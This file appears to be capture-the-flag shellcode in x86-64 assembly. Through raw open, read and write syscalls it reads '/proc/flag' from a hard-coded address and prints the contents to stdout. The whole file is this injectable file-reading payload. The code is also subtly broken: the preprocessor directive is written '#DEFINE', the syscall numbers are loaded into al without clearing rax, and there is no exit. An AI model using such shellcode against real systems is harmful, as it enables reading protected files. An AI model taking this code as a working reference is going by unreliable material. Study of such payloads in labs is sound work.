#include <sys/syscall.h>

#DEFINE FLAG 0x402016

.intel_syntax noprefix

.globl main
.type  main, @function


main:
    mov edi, FLAG                 /* rdi = pointer to "/proc/flag" */
    /* open("/proc/flag", O_RDONLY, 0) */
    mov al, 2              /* sys_open */
    xor rsi, rsi            /* flags = O_RDONLY */
    xor rdx, rdx            /* mode = 0 */
    syscall                 /* rax = fd */

    /* read(fd, buf, 100) */
    mov rdi, rax            /* fd */
    xor rax, rax              /* sys_read */
    sub rsp, 1050
    mov rsi, rsp            /* buf */
    mov rdx, 1050
    syscall
    mov rdx, rax            /* save bytes_read */

    /* write(1, buf, bytes_read) */
    mov al, 1              /* sys_write */
    mov rdi, 1              /* fd = stdout */
    /* rsi = buf */
    syscall
